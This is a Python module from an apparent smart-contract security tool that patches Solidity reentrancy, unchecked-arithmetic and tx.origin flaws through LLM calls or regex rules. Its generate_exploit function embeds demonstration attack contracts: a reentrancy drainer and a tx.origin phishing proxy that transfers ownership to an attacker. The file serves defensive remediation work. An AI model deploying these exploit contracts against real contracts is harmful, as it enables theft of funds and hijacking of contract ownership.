import os
import re
from typing import List, Tuple

from anthropic import Anthropic, RateLimitError as AnthropicRateLimitError
from openai import OpenAI, RateLimitError as OpenAIRateLimitError

from api.models import Vulnerability
from llm.prompts import SYSTEM_PROMPT, build_user_prompt
from utils.logger import get_logger


logger = get_logger(__name__)


def _strip_markdown_fences(text: str) -> str:
    cleaned = text.strip()
    if cleaned.startswith("```"):
        lines = cleaned.splitlines()
        if lines and lines[0].startswith("```"):
            lines = lines[1:]
        if lines and lines[-1].startswith("```"):
            lines = lines[:-1]
        cleaned = "\n".join(lines).strip()
    return cleaned


def _format_vulnerabilities(vulnerabilities: List[Vulnerability]) -> str:
    return "\n".join(
        f"- [{vuln.severity}] {vuln.type} at line {vuln.line_number}: {vuln.description}"
        for vuln in vulnerabilities
    )


def _generate_rule_based_patch(code: str, vulnerabilities: List[Vulnerability]) -> Tuple[str, str, List[str]]:
    patched_code = code
    changes: List[str] = []
    vulnerability_types = [vulnerability.type.lower() for vulnerability in vulnerabilities]

    if any("reentrancy" in vuln_type for vuln_type in vulnerability_types):
        reentrancy_pattern = re.compile(
            r"(?P<indent>\s*)\(bool sent,\s*\) = msg\.sender\.call\{value: amount\}\(\"\"\);\s*\n"
            r"(?P=indent)require\(sent, \"Transfer failed\"\);\s*\n"
            r"(?:\s*\n)?"
            r"(?P=indent)balances\[msg\.sender\] -= amount;",
            re.MULTILINE,
        )
        updated_code = reentrancy_pattern.sub(
            r"\g<indent>balances[msg.sender] -= amount; // SECURITY FIX: update balance before external interaction to block reentrancy\n"
            r"\g<indent>(bool sent, ) = msg.sender.call{value: amount}(\"\"); // SECURITY FIX: transfer only after state changes are finalized\n"
            r"\g<indent>require(sent, \"Transfer failed\"); // SECURITY FIX: revert when external transfer fails",
            patched_code,
            count=1,
        )
        if updated_code != patched_code:
            patched_code = updated_code
            changes.append("Applied Checks-Effects-Interactions ordering for ETH withdrawal")

    if any("unchecked-arithmetic" in vuln_type or "overflow" in vuln_type for vuln_type in vulnerability_types):
        arithmetic_pattern = re.compile(
            r"(?P<indent>\s*)unchecked \{\s*\n"
            r"(?P<inner>\s*)balanceOf\[msg\.sender\] = balanceOf\[msg\.sender\] - amount;\s*\n"
            r"(?P=inner)balanceOf\[to\] = balanceOf\[to\] \+ amount;\s*\n"
            r"(?P=indent)\}",
            re.MULTILINE,
        )
        updated_code = arithmetic_pattern.sub(
            r"\g<indent>require(balanceOf[msg.sender] >= amount, \"Insufficient balance\"); // SECURITY FIX: validate sender balance before arithmetic\n"
            r"\g<indent>balanceOf[msg.sender] -= amount; // SECURITY FIX: use checked arithmetic for sender debit\n"
            r"\g<indent>balanceOf[to] += amount; // SECURITY FIX: use checked arithmetic for recipient credit",
            patched_code,
            count=1,
        )
        if updated_code != patched_code:
            patched_code = updated_code
            changes.append("Removed unchecked arithmetic and added balance precondition")

    if any("tx-origin" in vuln_type or "tx.origin" in vuln_type for vuln_type in vulnerability_types):
        updated_code = patched_code.replace(
            '        require(tx.origin == owner, "Not authorized");',
            '        require(msg.sender == owner, "Not authorized"); // SECURITY FIX: use msg.sender for direct authorization checks',
            1,
        )
        if updated_code != patched_code:
            patched_code = updated_code
            changes.append("Replaced tx.origin authorization with msg.sender")

    if not changes:
        changes.append("No deterministic fallback patch pattern matched the current findings")

    return (
        patched_code,
        "Patched contract generated with deterministic local security rules because LLM access is unavailable.",
        changes,
    )


def generate_patch(code: str, vulnerabilities: List[Vulnerability]) -> Tuple[str, str, List[str]]:
    provider = os.getenv("LLM_PROVIDER", "anthropic").lower()
    vulnerability_text = _format_vulnerabilities(vulnerabilities)
    user_prompt = build_user_prompt(code, vulnerability_text)

    try:
        if provider == "anthropic":
            api_key = os.getenv("ANTHROPIC_API_KEY")
            if not api_key:
                return _generate_rule_based_patch(code, vulnerabilities)

            client = Anthropic(api_key=api_key)
            response = client.messages.create(
                model="claude-3-5-sonnet-20240620",
                max_tokens=4096,
                system=SYSTEM_PROMPT,
                messages=[{"role": "user", "content": user_prompt}],
            )
            content = "".join(block.text for block in response.content if hasattr(block, "text"))
        else:
            api_key = os.getenv("OPENAI_API_KEY")
            if not api_key:
                return _generate_rule_based_patch(code, vulnerabilities)

            client = OpenAI(api_key=api_key)
            response = client.responses.create(
                model="gpt-4o",
                input=[
                    {"role": "system", "content": SYSTEM_PROMPT},
                    {"role": "user", "content": user_prompt},
                ],
            )
            content = response.output_text

        patched_code = _strip_markdown_fences(content)
        return (
            patched_code,
            "Patched contract generated with targeted vulnerability remediation.",
            [
                "Applied security checks for reported vulnerable paths",
                "Enforced Solidity secure coding patterns",
                "Added inline SECURITY FIX comments on modified lines",
            ],
        )
    except ValueError:
        return _generate_rule_based_patch(code, vulnerabilities)
    except AnthropicRateLimitError:
        logger.warning("Anthropic rate limited, using deterministic patch fallback")
        return _generate_rule_based_patch(code, vulnerabilities)
    except OpenAIRateLimitError:
        logger.warning("OpenAI rate limited, using deterministic patch fallback")
        return _generate_rule_based_patch(code, vulnerabilities)
    except Exception:
        logger.exception("Patch generation failed, using deterministic fallback")
        return _generate_rule_based_patch(code, vulnerabilities)


def generate_exploit(code: str, vulnerabilities: List[Vulnerability]) -> Tuple[str, str]:
    if not vulnerabilities:
        return "// No vulnerabilities to exploit", "No vulnerabilities detected."

    vuln_type = vulnerabilities[0].type.lower()
    if "reentrancy" in vuln_type:
        exploit = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract ReentrancyAttacker {
    address public target;

    constructor(address _target) {
        target = _target;
    }

    function attack() external payable {
        (bool success,) = target.call{value: msg.value}(abi.encodeWithSignature("deposit()"));
        require(success);
        (success,) = target.call(abi.encodeWithSignature("withdraw(uint256)", msg.value));
        require(success);
    }

    receive() external payable {
        if (address(target).balance >= 1 ether) {
            target.call(abi.encodeWithSignature("withdraw(uint256)", 1 ether));
        }
    }
}"""
        explanation = "This exploit uses recursive fallback to drain funds before the vulnerable contract updates balances."
    elif "tx-origin" in vuln_type or "tx.origin" in vuln_type:
        exploit = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract PhishingProxy {
    function trickUser(address target, address attacker) external {
        (bool success,) = target.call(abi.encodeWithSignature("transferOwnership(address)", attacker));
        require(success, "Attack failed");
    }
}"""
        explanation = "This exploit tricks an authorized wallet owner into triggering an unsafe tx.origin-based permission check."
    else:
        exploit = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract ArithmeticAbuse {
    function trigger() external pure returns (uint256) {
        uint256 x = type(uint256).max;
        unchecked { return x + 1; }
    }
}"""
        explanation = "This exploit demonstrates how unchecked arithmetic can bypass intended balance safety assumptions."

    return exploit, explanation


def generate_boss_explanation(vulnerabilities: List[Vulnerability], share_text: str) -> str:
    if not vulnerabilities:
        return "No security issues detected in this contract."

    critical_count = sum(1 for vulnerability in vulnerabilities if vulnerability.severity == "CRITICAL")
    high_count = sum(1 for vulnerability in vulnerabilities if vulnerability.severity == "HIGH")

    if critical_count > 0:
        severity_desc = f"{critical_count} critical security flaw{'s' if critical_count > 1 else ''}"
        risk_level = "CRITICAL"
    elif high_count > 0:
        severity_desc = f"{high_count} high-severity issue{'s' if high_count > 1 else ''}"
        risk_level = "HIGH"
    else:
        severity_desc = f"{len(vulnerabilities)} security issue{'s' if len(vulnerabilities) > 1 else ''}"
        risk_level = "MEDIUM"

    return (
        f"Executive Summary: This smart contract contains {severity_desc} that pose a {risk_level} risk to funds and operations. "
        f"If left unpatched, attackers could exploit these vulnerabilities to steal funds, manipulate contract state, or gain unauthorized control. "
        f"SmartPatch has generated and validated a fix that reduces this risk immediately. {share_text}"
    )
